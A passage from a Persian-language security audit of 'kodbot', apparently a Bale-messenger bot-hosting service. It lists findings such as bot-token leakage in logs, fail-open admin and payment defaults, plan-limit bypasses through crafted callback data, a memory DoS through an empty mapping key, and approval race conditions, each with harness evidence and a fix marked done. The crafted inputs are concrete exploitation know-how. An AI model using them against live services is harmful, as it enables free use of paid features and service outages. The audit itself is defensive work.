| M-39 | ارسال همگانی روی خطاهای دائمی هم ۳ بار retry می‌کند، retry_after/429 را نادیده می‌گیرد و در هر تلاش کوئری DB اضافه می‌زند | `kodbot/services/broadcast.py` | عملکرد |
| M-40 | ترکیب ایموجی تا ۱۸ درخواست HEAD ترتیبی (تا ۷۲ ثانیه) + GET در ترد آپدیت، بدون محدودیت نرخ؛ قابل استفاده برای اشغال همه‌ی تردها | `kodbot/services/emoji.py` | عملکرد |
| M-41 | get_setting همه‌ی خطاهای DB را می‌بلعد و مقدار پیش‌فرض (از جمله توکن تستی پرداخت) برمی‌گرداند | `kodbot/db/settings_store.py` | مدیریت خطا |
| M-42 | درج متن کنترل‌شده توسط کاربر در پیام‌های Markdown بدون escape یا fallback؛ پیام‌ها (خوش‌آمد، اعلان تیکت به ادمین، پیام ادمین، پیام همگانی چالش) بی‌صدا ارسال نمی‌شوند | `kodbot/handlers/routes/community.py` | مدیریت خطا |
| M-43 | خطاهای خواندن zip در extract_db_files_from_zip به DeployError تبدیل نمی‌شوند و کاربر بی‌پاسخ می‌ماند | `kodbot/services/hosting/databases.py` | مدیریت خطا |
| M-44 | callback enter_discount پلن/مدت را بدون اعتبارسنجی می‌پذیرد: دور زدن گارد قیمت checkout (خرید پلن free با مبلغ صفر) و گیرکردن state با KeyError | `kodbot/handlers/routes/commerce.py` | اعتبارسنجی |
| M-45 | ارسال کد چالش: نام فایل کاربر بدون پاک‌سازی در مسیر، بدون سقف حجم/نوع، بدون بررسی وجود/مهلت چالش و بدون بازخورد در شکست | `kodbot/handlers/routes/community.py` | اعتبارسنجی |
| M-46 | دور زدن سهمیه‌ی روزانه‌ی استخراج: درخواست‌های pending/rejected شمرده نمی‌شوند | `kodbot/services/web_scrape.py` | اعتبارسنجی |
| M-47 | همه‌ی کتابخانه‌های کاربران در site-packages مشترک خود میزبان نصب می‌شوند | `kodbot/services/hosting/requirements.py` | معماری |

### M-01 — توکن ربات در لاگ‌ها ثبت می‌شود (خطاهای شبکه‌ی api و حلقه‌ی اصلی)

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-06
- **فایل و محل دقیق:**
  - `kodbot/bale/client.py` — api (L19-L21)؛ app.py main (L113-L115، L94-L95)
- **فایلهای مرتبط دیگر:** `kodbot/app.py`, `kodbot/core/logger.py`
- **توضیح مشکل:** پیام استثنای requests شامل مسیر URL است و BASE_URL توکن را در مسیر دارد؛ api() آن را با log.error ثبت و در dict خروجی (error) برمی‌گرداند و حلقه‌ی اصلی app هم خطای get_updates را با {e} لاگ می‌کند.
- **شرایط وقوع:** هر قطعی/timeout شبکه یا DNS به tapi.bale.ai (رایج در Railway).
- **تأثیر احتمالی:** توکن در لاگ‌های Railway (قابل مشاهده برای همه‌ی اعضای پروژه/ابزارهای جمع‌آوری لاگ) ذخیره می‌شود.
- **دلیل قرار گرفتن در سطح متوسط:** افشای سرّ در لاگ (فقط برای اپراتورها، نه کاربر نهایی) → متوسط.
- **راهکار اصلاح:** در api و get_updates/حلقه‌ی اصلی فقط type(e).__name__ (و در صورت نیاز status) لاگ شود و error در dict بدون URL باشد؛ به‌علاوه یک logging.Filter در core/logger که رشته‌ی bot{TOKEN} را با bot*** جایگزین کند (دفاع در عمق).
- **شواهد:** Harness: patch BASE_URL='http://127.0.0.1:9/botT0KEN_SECRET_123' (پورت محلی بسته) → api('sendMessage') لاگ کرد: `API Error [sendMessage]: HTTPConnectionPool(host='127.0.0.1', port=9): Max retries exceeded with url: /botT0KEN_SECRET_123/sendMessage ...` و همین متن در returned['error'] بود.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-02 — پیش‌فرض‌های fail-open برای ADMIN_IDS و PAYMENT_TOKEN، parse شکننده و تکرار parse در managers

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-11
- **فایل و محل دقیق:**
  - `kodbot/config/settings.py` — L14-L15؛ handlers/admin/managers.py L28، L114، L136
- **فایلهای مرتبط دیگر:** `kodbot/handlers/admin/managers.py`, `kodbot/services/payments.py`
- **توضیح مشکل:** اگر ADMIN_IDS تنظیم نشود یک شناسه‌ی ثابت خارجی مدیر کامل می‌شود و اگر PAYMENT_TOKEN تنظیم نشود (و مدیر توکن را در پنل ثبت نکرده باشد) فاکتورها با توکن تستی کیف‌پول صادر می‌شوند (پرداخت آزمایشی → فعال‌سازی اشتراک واقعی). parse بدون پاک‌سازی است: مقدار '111,' یا ' ' یا '111;222' هنگام import با ValueError کل ربات را از کار می‌اندازد. managers.py همان پیش‌فرض را سه بار با os.getenv و منطق متفاوت (isdigit) دوباره parse می‌کند.
- **شرایط وقوع:** استقرار بدون env کامل (مثلاً سرویس جدید/staging در Railway) یا یک کامای اضافه در ADMIN_IDS.
- **تأثیر احتمالی:** دسترسی مدیر برای شناسه‌ی سخت‌کد شده، اشتراک رایگان با پرداخت آزمایشی، یا از کار افتادن کامل سرویس در استارت.
- **دلیل قرار گرفتن در سطح متوسط:** وابسته به پیکربندی نادرست؛ اثر امنیتی/مالی جدی ولی شرط وقوع محدود → متوسط.
- **راهکار اصلاح:** یک parser واحد در settings (split، strip، isdigit، حذف خالی‌ها، لاگ هشدار برای مقادیر نامعتبر)؛ نبود ADMIN_IDS → لیست خالی + log.error (fail-closed)؛ نبود PAYMENT_TOKEN → None و send_invoice در نبود توکن معتبر (env یا DB) خرید را رد کند و به مدیر اعلان دهد. managers.py از همین BASE_ADMIN_IDS استفاده کند. تغییر رفتار باید مستند شود (اجرای بدون env دیگر مدیر پیش‌فرض ندارد).
- **شواهد:** Harness: ADMIN_IDS='111,' → ValueError invalid literal for int() with base 10: ''؛ ' ' و '111;222' هم crash؛ بدون env → ADMIN_IDS=[2063033830] و PAYMENT_TOKEN با WALLET-TEST شروع می‌شود. services/payments.py L18: `pt = get_setting("payment_token", settings.PAYMENT_TOKEN)`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-03 — دور زدن محدودیت پلن و فعال‌سازی در مسیرهای کتابخانه (میرور شخصی و کتابخانه‌ی اختصاصی)

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G4_routes-09, G8-16
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/libraries.py` — route_callback شاخه‌های custom_lib/new_custom_lib/set_mirror/custom_mirror/select_mirror/use_lib_key (L36-L73) و route_state custom_lib_name (L83-L94)
  - `kodbot/handlers/libraries.py` — handle_new_custom_lib (L235-L245)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/libraries.py`
- **توضیح مشکل:** فقط شاخه‌ی install_lib فعال‌بودن کاربر را چک می‌کند و فقط هندلرهای نمایشی (handle_install_lib برای دکمه‌ی میرور، handle_custom_lib برای custom_library) پلن را چک می‌کنند. callbackهای set_mirror/custom_mirror/select_mirror مستقیماً state install_lib_name را می‌سازند (بدون is_active_user و بدون personal_mirror)، و new_custom_lib (handle_new_custom_lib) بدون بررسی plan['custom_library'] state custom_lib_name را می‌سازد که در route_state به INSERT در custom_libraries می‌رسد.
  - _جنبهی تکمیلی (G8-16):_ بررسی plan['custom_library'] فقط در handle_custom_lib (نمایش منو) انجام می‌شود؛ new_custom_lib و state های بعدی و use_lib_key هیچ بررسی پلنی ندارند.
- **شرایط وقوع:** کاربر غیرفعال یا دارای پلن رایگان callbackهای select_mirror:<name>، custom_mirror یا new_custom_lib را مستقیم بفرستد.
- **تأثیر احتمالی:** استفاده‌ی رایگان از قابلیت‌های پولی (میرور شخصی، کتابخانه‌ی اختصاصی)، ثبت درخواست نصب کتابخانه توسط کاربر غیرفعال؛ و در ترکیب با یافته‌ی ۰۴ امکان میرور دلخواه برای همه.
- **دلیل قرار گرفتن در سطح متوسط:** دور زدن محدودیت کسب‌وکار در سمت سرور، بدون افشای داده؛ «متوسط».
- **راهکار اصلاح:** یک تابع کمکی واحد در routes/libraries (یا access/plans) برای «کاربر فعال + ویژگی پلن» و فراخوانی آن در همه‌ی این شاخه‌ها و در stateهای custom_lib_name/set_mirror (اعتبارسنجی در نقطه‌ی اجرا، نه فقط نمایش دکمه). handle_new_custom_lib هم همان بررسی handle_custom_lib را انجام دهد.
- **شواهد:** routes/libraries.py L31-L35: فقط install_lib دارای if not is_active_user(...) and not is_admin(...). L54-L56: custom_mirror -> set_state(user_id, "set_mirror"). L57-L68: select_mirror -> set_state(user_id, "install_lib_name", {"mirror": mirror_url}). handlers/libraries.py L40-L45: mirror_allowed = plan["personal_mirror"] فقط برای درج دکمه؛ handle_custom_lib: if not plan["custom_library"]؛ handle_new_custom_lib بدون این بررسی set_state(user_id, "custom_lib_name").
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-04 — دور زدن محدودیت پلن و سقف تعداد پروژه‌ی وب با callback دست‌ساز (web_template:/use_template:)

- **دسته:** امنیتی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-07
- **فایل و محل دقیق:**
  - `kodbot/handlers/web/projects.py` — handle_web_new_project_with_template (L154-L167)، handle_use_template (L433-L445)، handle_web_new_project (L100-L151)؛ ساخت پروژه در handlers/routes/web.py route_state web_project_name (L193-L224)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/routes/web.py`, `kodbot/handlers/web/helpers.py`
- **توضیح مشکل:** بررسی web_assistant و max_web_projects فقط در منوهای handle_web_assistant_menu و handle_web_new_project انجام می‌شود. callbackهای web_template:<x> و use_template:<x> (که use_template حتی از handle_web_examples بدون هیچ gate در دسترس است) مستقیماً state web_project_name را تنظیم می‌کنند و route_state بدون هیچ بررسی پلن/سقف، پروژه را INSERT می‌کند. کاربر رایگان (max_web_projects=0) یا basic (سقف ۳) می‌تواند تعداد نامحدود پروژه بسازد؛ بررسی و درج هم atomic نیست.
- **شرایط وقوع:** کاربر غیرمجاز callback_data 'use_template:blog' یا 'web_template:simple' (یا دکمه‌های منوی web_examples) را می‌فرستد و سپس یک نام ارسال می‌کند؛ تکرار.
- **تأثیر احتمالی:** دور زدن مدل فروش (قابلیت پولی برای کاربر رایگان)، رشد نامحدود جدول web_projects.
- **دلیل قرار گرفتن در سطح متوسط:** دور زدن محدودیت/مجوز پلن در سطح handler؛ اثر محدود به این قابلیت؛ متوسط.
- **راهکار اصلاح:** یک تابع کمکی واحد در projects.py (مثلاً _can_create_web_project(user_id) با get_effective_plan و شمارش) و فراخوانی آن هم در شروع (web_template:/use_template:) و هم — مهم‌تر — در نقطه‌ی اجرای INSERT در routes/web.py web_project_name، ترجیحاً با شمارش و درج در یک تراکنش BEGIN IMMEDIATE.
- **شواهد:** harness: کاربر فعال با plan='free'؛ cb('use_template:blog') + msg('proj1') و cb('web_template:simple') + msg('proj2') → `SELECT id,user_id,name FROM web_projects` = [{'id': 1, 'user_id': 500, 'name': 'proj1'}, {'id': 2, 'user_id': 500, 'name': 'proj2'}].
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-05 — process_custom_lib_code با mappingهای اعتبارسنجی‌نشده (کلید خالی/کوتاه و مقدار طولانی) خروجی را منفجر می‌کند (DoS حافظه) و کد را خراب می‌کند

- **دسته:** امنیتی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G8-14
- **فایل و محل دقیق:**
  - `kodbot/services/libraries.py` — process_custom_lib_code (L63-L68) + routes/libraries.py route_state custom_lib_mappings (L112-L121)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/routes/libraries.py`
- **توضیح مشکل:** str.replace بدون مرز توکن برای هر mapping اجرا می‌شود؛ کلید خالی ('=X') باعث درج مقدار بین همه‌ی کاراکترها می‌شود و کلید یک‌حرفی با مقدار چند هزار کاراکتری، کد چند مگابایتی پروژه را به صدها مگابایت تبدیل می‌کند (validate_project_code آن را روی دیسک می‌نویسد). در حال حاضر به‌خاطر باگ G8-15 mappingها ذخیره نمی‌شوند و این مسیر نهفته است، اما با رفع G8-15 فوراً قابل بهره‌برداری می‌شود.
- **شرایط وقوع:** پس از رفع G8-15: کاربر کتابخانه‌ی اختصاصی با mapping '=<۴۰۰۰ کاراکتر>' بسازد و پروژه‌ای بزرگ دیپلوی کند.
- **تأثیر احتمالی:** مصرف شدید حافظه/دیسک و احتمال OOM-kill پروسه‌ی کدبات (قطعی برای همه)، خراب شدن کد کاربر.
- **دلیل قرار گرفتن در سطح متوسط:** DoS قابل‌دسترس برای کاربر عادی ولی فعلاً نهفته (به باگ دیگری وابسته).
- **راهکار اصلاح:** در ذخیره‌ی mapping (routes/libraries) فقط کلید/مقدار identifier یا dotted-name معتبر (str.isidentifier) با طول محدود و تعداد mapping محدود پذیرفته شود؛ در process_custom_lib_code جایگزینی با مرز کلمه (re با \b و re.escape، یا tokenize روی NAMEها) و سقف اندازه‌ی خروجی اعمال شود.
- **شواهد:** Harness: process_custom_lib_code("print('hello')\n"*100, {'': 'X'*50}) → طول 1500 → 76550. routes/libraries.py L118-L119: k, v = line.split('=', 1); mappings[k.strip()] = v.strip() بدون اعتبارسنجی.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-06 — اتصال‌های SQLite هرگز صریحاً بسته نمی‌شوند و init_db به استفاده از اتصال پس از خروج از with وابسته است

- **دسته:** دیتابیس | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G7-13, G2-11
- **فایل و محل دقیق:**
  - `kodbot/db/connection.py` — get_db (L10-L15)؛ db/schema.py init_db (L323-L424)
  - `kodbot/services/hosting/env_vars.py` — env_vars: L75، L95، L126، L132؛ updates: L139، L184، L207؛ requirements: L110، L133، L205؛ ریشه: kodbot/db/connection.py get_db (L10-L15)
- **فایلهای مرتبط دیگر:** `kodbot/db/schema.py`, `kodbot/services/hosting/env_vars.py`, `kodbot/services/hosting/requirements.py`, `kodbot/services/hosting/updates.py`
- **توضیح مشکل:** context manager خود sqlite3.Connection فقط commit/rollback می‌کند و اتصال را نمی‌بندد؛ ۲۰۷ استفاده‌ی `with get_db() as conn` بستن را به GC می‌سپارند (در CPython معمولاً با refcount، ولی تضمینی نیست و در محیط‌هایی که اتصال را wrap می‌کنند به کمبود file descriptor انجامیده). init_db بعد از پایان دو بلوک with (L323-L337، L340-L376) از همان conn در L379-L424 برای migrationها استفاده می‌کند؛ پس اصلاح get_db برای بستن اتصال، بدون اصلاح schema.py مهاجرت‌ها را می‌شکند. همچنین PRAGMA busy_timeout=5000 مقدار timeout=10 را بی‌اثر می‌کند (انتظار واقعی ۵ ثانیه).
  - _جنبهی تکمیلی (G2-11):_ get_db یک sqlite3.Connection خام برمی‌گرداند؛ context manager آن فقط commit/rollback می‌کند و close نمی‌کند. بستن به شمارش ارجاع CPython در پایان تابع واگذار شده؛ اگر استثنا رخ دهد frame/traceback اتصال را باز نگه می‌دارد، و هر اتصال PRAGMA journal_mode=WAL را دوباره اجرا می‌کند. در Python 3.13 برای هر اتصال بسته‌نشده ResourceWarning داده می‌شود.
- **شرایط وقوع:** بار هم‌زمان (۱۶ worker + watchdog + threadهای _run_async)، استثناهایی که frameها را در traceback نگه می‌دارند، یا اجرای غیر-CPython.
- **تأثیر احتمالی:** نشت file descriptor/حافظه و قفل‌های طولانی‌تر؛ ریسک «too many open files».
- **دلیل قرار گرفتن در سطح متوسط:** مدیریت منابع در شرایط خاص؛ گزارش قبلی (REFACTORING_REPORT §12.2) مشاهده‌ی عملی آن را ثبت کرده.
- **راهکار اصلاح:** get_db را به contextmanager تبدیل کنید که commit (در موفقیت)/rollback (در خطا) و سپس close انجام دهد — API `with get_db() as conn` بدون تغییر می‌ماند؛ AST-scan نشان داد فقط schema.py از conn بعد از with استفاده می‌کند و همه‌ی cursorها داخل with fetch می‌شوند (bot_store.py و env_vars.py بررسی شدند). در schema.py migrationهای L379-L424 داخل یک with جدید منتقل شوند. busy_timeout با timeout یکسان شود (مثلاً 10000).
- **شواهد:** Harness: `with get_db() as c: ...` سپس بیرون از with: c.execute('SELECT 1').fetchone()[0] = 1 (اتصال باز است). AST-scan روی کل پروژه: ۲۰۷ استفاده‌ی with، تنها استفاده‌ی پس از with در kodbot/db/schema.py خطوط 380-422.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-07 — رقابت در تأیید/رد بازو استور: قفل غیراتمی و UPDATE بدون شرط وضعیت باعث ثبت هم تأیید و هم رد می‌شود

- **دسته:** همزمانی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G5-04
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/bot_store.py` — handle_botstore_approve (L74-L109)، handle_botstore_reject (L112-L133)؛ ریشه در services/request_locks._mark_locked (L18-L34)
- **فایلهای مرتبط دیگر:** `kodbot/services/request_locks.py`
- **توضیح مشکل:** هر دو هندلر اول status را می‌خوانند، بعد _mark_locked را صدا می‌زنند که SELECT و سپس INSERT…ON CONFLICT DO UPDATE است. این عملیات اتمی نیست (SELECT بیرون تراکنش نوشتن اجرا می‌شود و DO UPDATE قفل قبلی را بازنویسی می‌کند). در آخر هم UPDATE bot_store_submissions بدون `AND status='pending'` اجرا می‌شود. دو callback هم‌زمان (دو مدیر، یا یک مدیر که سریع روی تأیید و رد می‌زند؛ آپدیت‌ها موازی پردازش می‌شوند) هر دو از بررسی‌ها عبور می‌کنند. UNIQUE روی featured_bots.submission_id فقط جلوی دو تأیید را می‌گیرد، نه ترکیب تأیید و رد.
- **شرایط وقوع:** دو مدیر هم‌زمان یک درخواست را بررسی می‌کنند (پیام notification برای همه‌ی مدیران می‌رود)، یا یک مدیر با فاصله‌ی چند میلی‌ثانیه دو دکمه را می‌زند.
- **تأثیر احتمالی:** کاربر هم پیام «رد شد» و هم «تأیید شد» می‌گیرد. بازو همگانی می‌شود و وضعیت نهایی submission و قفل با هم ناسازگارند (مثلاً قفل=rejected و status=approved). در حالت تأیید دوگانه هم یک استثنای IntegrityError در لاگ می‌ماند.
- **دلیل قرار گرفتن در سطح متوسط:** مشکل هم‌زمانی محدود با پیامد ناسازگاری داده و پیام متناقض به کاربر → متوسط.
- **راهکار اصلاح:** تصاحب را اتمی کنید: در _mark_locked (فایل services/request_locks.py) از `INSERT INTO admin_request_locks(...) VALUES(...) ON CONFLICT(scope,ref_id) DO NOTHING` استفاده کنید و موفقیت را با rowcount==1 بسنجید (یا `UPDATE ... SET decision=? WHERE scope=? AND ref_id=? AND decision IS NULL`). در bot_store.py هم تغییر وضعیت را شرطی کنید: `UPDATE bot_store_submissions SET status=?, ... WHERE id=? AND status='pending'`. اگر rowcount==0 بود، کار را متوقف کنید و درج featured_bots و broadcast را فقط بعد از UPDATE موفق در همان تراکنش انجام دهید. اگر نوشتن DB شکست خورد، قفل هم باید آزاد شود (یا قفل و UPDATE در یک تراکنش باشند).
- **شواهد:** Harness: یک submission در حالت pending و مدیران 111 و 112 (extra). get_db ماژول request_locks را wrap کردم تا بعد از SELECT در _mark_locked ۰.۳ ثانیه مکث کند (فقط برای بزرگ کردن پنجره‌ی رقابتی که در کد هست). سپس دو thread: cb(111,'botstore_approve:1') و cb(112,'botstore_reject:1'). نتیجه: submission={'status':'approved','reviewed_by':111}، featured_bots=1، lock={'decision':'rejected','handled_by':112}، و کاربر 222 این پیام‌ها را گرفت: «❌ درخواست بازوی شما رد شد.»، «⭐ بازوی منتخب جدید…» و «🎉 بازوی شما تایید شد!».
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-08 — state پیام همگانی بعد از اتمام ارسال پاک می‌شود و پیام‌های هم‌زمان (آلبوم یا ارسال دوباره) چند ارسال همگانی کامل راه می‌اندازند

- **دسته:** همزمانی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G5-03
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/communication.py` — handle_broadcast_content (L25-L52)؛ همین الگو: content.handle_admin_news_input شاخه‌ی admin_broadcast_news (L59-L68) و bots.handle_admin_promote_bot (L123-L147)
- **فایلهای مرتبط دیگر:** `kodbot/db/user_state.py`, `kodbot/handlers/admin/bots.py`, `kodbot/handlers/admin/content.py`
- **توضیح مشکل:** app.py آپدیت‌ها را با ThreadPoolExecutor(16) هم‌زمان پردازش می‌کند. این هندلرها state را می‌خوانند، ارسال همگانی را هم‌زمان (sync) روی همه‌ی کاربران اجرا می‌کنند (بسته به تعداد کاربران چند دقیقه طول می‌کشد) و فقط در پایان clear_state می‌زنند. هر پیام دیگری از مدیر که در این فاصله برسد (عکس‌های یک آلبوم که چند message جدا هستند، یا ارسال دوباره‌ی متن) هنوز state را broadcast_waiting_msg/admin_broadcast_news/admin_promote_bot می‌بیند و یک ارسال همگانی کامل دیگر راه می‌اندازد. در promote، یک رکورد featured_bots تکراری هم ثبت می‌شود (submission_id=NULL جلوی تکرار را نمی‌گیرد). news_items هم برای هر پیام یک ردیف با broadcasted=1 می‌گیرد، حتی پیش از ارسال واقعی.
- **شرایط وقوع:** مدیر در حالت پیام همگانی آلبوم چندعکسی می‌فرستد، یا متن را دو بار پشت سر هم ارسال می‌کند، یا در حین ارسال طولانی پیام دیگری می‌دهد.
- **تأثیر احتمالی:** ارسال تکراری اسپم به همه‌ی کاربران، مصرف چندبرابر سهمیه‌ی API بله (خطر rate-limit برای کل ربات)، اشغال چند worker از ۱۶ worker پردازش آپدیت برای چند دقیقه، و رکوردهای تکراری در news_items/featured_bots.
- **دلیل قرار گرفتن در سطح متوسط:** مشکل هم‌زمانی محدود که فقط با اقدام مدیر رخ می‌دهد، اما اثرش به همه‌ی کاربران و پایداری سرویس می‌رسد → متوسط.
- **راهکار اصلاح:** در هر سه هندلر state را پیش از هر کار سنگین به‌صورت اتمی تصاحب کنید: یک تابع کمکی در db/user_state مثل `pop_state_if(user_id, expected_state)` با `DELETE FROM user_states WHERE user_id=? AND state=? RETURNING data` (یا DELETE و بررسی rowcount) که فقط برای اولین پیام True برگرداند؛ پیام‌های بعدی به مسیر عادی می‌روند. سپس ارسال همگانی را با core.background (یا threading.Thread daemon، مثل شاخه‌ی new_challenge) در پس‌زمینه اجرا کنید و نتیجه‌ی موفق/ناموفق را بعداً برای مدیر بفرستید. اگر پشتیبانی واقعی از آلبوم لازم است، media_group_id را جمع کنید؛ در غیر این صورت به مدیر بگویید فقط یک پیام پذیرفته می‌شود.
- **شواهد:** Harness با requests.post کند (هر فراخوانی 0.1 ثانیه) و کاربران 111/222/333: set_state(111,'broadcast_waiting_msg') و سه message عکس هم‌زمان در سه thread (شبیه آلبوم) → کاربر 222 سه sendPhoto گرفت (F0, F1, F2)، یعنی سه ارسال همگانی کامل. با admin_broadcast_news و سه متن هم‌زمان، سه خبر به 222 رسید و ۶ ردیف در news_items ثبت شد. کد: communication.py L50-52 `_broadcast_to_all_users(...)` و بعد `clear_state(user_id)`.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-09 — تأیید/رد درخواست سازمانی بدون قفل، بدون UPDATE شرطی و بدون بررسی نوع درخواست

- **دسته:** همزمانی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G5-05
- **فایل و محل دقیق:**
  - `kodbot/handlers/admin/requests.py` — handle_admin_approve_enterprise (L92-L128)، handle_admin_reject_enterprise (L131-L158)
- **توضیح مشکل:** هر دو تابع status را می‌خوانند و بعد بدون شرط `UPDATE pending_requests SET status=... WHERE id=?` اجرا می‌کنند. برخلاف bot_store، _mark_locked هم ندارند. دو callback هم‌زمان (approve+approve یا approve+reject) هر دو اجرا می‌شوند. همچنین نوع درخواست (req['type']=='enterprise') بررسی نمی‌شود. callback ساختگی «admin_reject_enterprise:<id درخواست deploy>» درخواست استقرار را rejected می‌کند ولی deployed_bots را تغییر نمی‌دهد و پیام اشتباه «درخواست پنل سازمانی» برای کاربر می‌فرستد. «admin_approve_enterprise:<id هر درخواستی>» هم کاربر را enterprise می‌کند.
- **شرایط وقوع:** دو مدیر هم‌زمان یک درخواست سازمانی را پردازش می‌کنند یا یک مدیر دو بار می‌زند. برای مورد نوع، مدیر callback ساختگی می‌فرستد (فقط مدیر).
- **تأثیر احتمالی:** پیام‌های تکراری یا متناقض به کاربر، و ناسازگاری pending_requests با users.plan (مثلاً status=rejected ولی plan=enterprise). ناسازگاری pending_requests و deployed_bots در مسیر نوع اشتباه.
- **دلیل قرار گرفتن در سطح متوسط:** هم‌زمانی محدود و اعتبارسنجی ناقص در عملیات فقط-مدیر → متوسط.
- **راهکار اصلاح:** در هر دو تابع: `UPDATE pending_requests SET status=? WHERE id=? AND status='pending' AND type='enterprise'` و ادامه فقط اگر rowcount==1 بود. ارتقای users.plan در همان تراکنش انجام شود و پیام‌ها بعد از commit موفق ارسال شوند. برای یکدستی با بقیه‌ی درخواست‌ها می‌توان از _mark_locked اتمی‌شده (G5-04) با scope='enterprise' هم استفاده کرد.
- **شواهد:** کد: requests.py L101-L116 (SELECT، سپس UPDATE بدون شرط status/type). Harness: درخواست id=2 از نوع deploy با cb(111,'admin_reject_enterprise:2') → pending_requests(2)=('rejected','deploy') و deployed_bots دست‌نخورده ماند. رقابت دوگانه همان الگوی check-then-act در G5-04 است که آن‌جا بازتولید شد.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-10 — پایان رد استقرار بدون بررسی مجدد وضعیت؛ رد کردن رباتی که در همین فاصله تأیید و اجرا شده

- **دسته:** همزمانی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-04, G4_routes-08
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_admin_reject_deploy (L303-L325) و routes/admin.py route_state شاخه‌ی reject_deploy_reason (L397-L414)
  - `kodbot/handlers/routes/admin.py` — route_state شاخه reject_deploy_reason (L397-L414) و reject_lib_reason (L418-L433)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/libraries.py`, `kodbot/handlers/routes/admin.py`
- **توضیح مشکل:** handle_admin_reject_deploy فقط در لحظه‌ی کلیک pending بودن را بررسی و state reject_deploy_reason را تنظیم می‌کند. پایان‌دهنده در routes/admin.py بدون هیچ شرطی (نه نوع، نه وضعیت) deployed_bots را rejected و درخواست را rejected می‌کند. اگر در فاصله‌ی تایپ دلیل، مدیر دیگری تأیید کند (ربات running و پروسه اجرا)، رد بعدی status را rejected می‌کند درحالی‌که پروسه در حال اجراست؛ از آن پس _guard_bot (MANAGEABLE_STATUSES) توقف و ری‌استارت را برای صاحب و مدیر مسدود می‌کند، watchdog هم آن را پایش نمی‌کند و تنها راه حذف کامل ربات است. با req_id از نوع deploy_update نیز ربات زنده rejected می‌شود. update.py همین را با finish_reject_update اتمیک حل کرده است.
  - _جنبهی تکمیلی (G4_routes-08):_ handle_admin_reject_deploy/handle_admin_reject_lib فقط در لحظه‌ی کلیک وضعیت pending را چک و state را تنظیم می‌کنند. اما شاخه‌ی ورود دلیل در این فایل بدون بررسی status، deployed_bots/library_installs و pending_requests را rejected می‌کند. اگر در فاصله‌ی کلیک «رد» تا ارسال دلیل، همین یا ادمین دیگری درخواست را تأیید کند (ربات اجرا شده یا کتابخانه نصب شده)، وضعیت به rejected بازنویسی و به کاربر «رد شد» اعلام می‌شود در حالی که فرایند ربات در حال اجراست.
- **شرایط وقوع:** دو مدیر هم‌زمان، یا مدیری که رد را شروع کرده و پس از تأیید مدیر دیگر دلیل را می‌فرستد.
- **تأثیر احتمالی:** ربات در حال اجرا با وضعیت rejected و غیرقابل کنترل؛ پیام‌های متناقض (تأیید سپس رد) به کاربر؛ داده‌ی ناسازگار.
- **دلیل قرار گرفتن در سطح متوسط:** ناسازگاری وضعیت در اثر هم‌روندی محدود با اثر عملیاتی واقعی؛ متوسط.
- **راهکار اصلاح:** تابع finish_reject_deploy در deploy.py مشابه finish_reject_update با UPDATE pending_requests SET status='rejected' WHERE id=? AND type='deploy' AND status='pending' و فقط در صورت rowcount==1 به‌روزرسانی ربات (و پاک‌سازی پوشه طبق G3-01) و اطلاع به کاربر؛ routes/admin.py فقط آن را صدا بزند. در handle_admin_reject_deploy نیز req['type']=='deploy' بررسی شود.
- **شواهد:** routes/admin.py L401-L410: SELECT سپس UPDATE deployed_bots SET status='rejected' و UPDATE pending_requests SET status='rejected' بدون شرط؛ deploy.py L315 بررسی فقط هنگام کلیک؛ control.py _guard_bot (need_manageable) و lifecycle.stop_bot_service؛ watchdog.py L26-L28 فقط status='running'.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### M-11 — تأیید استقرار اتمیک نیست و نوع درخواست را بررسی نمی‌کند؛ اجرای دو پروسه‌ی هم‌زمان و پروسه‌ی یتیم

- **دسته:** همزمانی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G3-03
- **فایل و محل دقیق:**
  - `kodbot/handlers/hosting/deploy.py` — handle_admin_approve_deploy (L234-L300؛ بررسی در L243-L248، UPDATE در L256-L266، اجرا در L271)
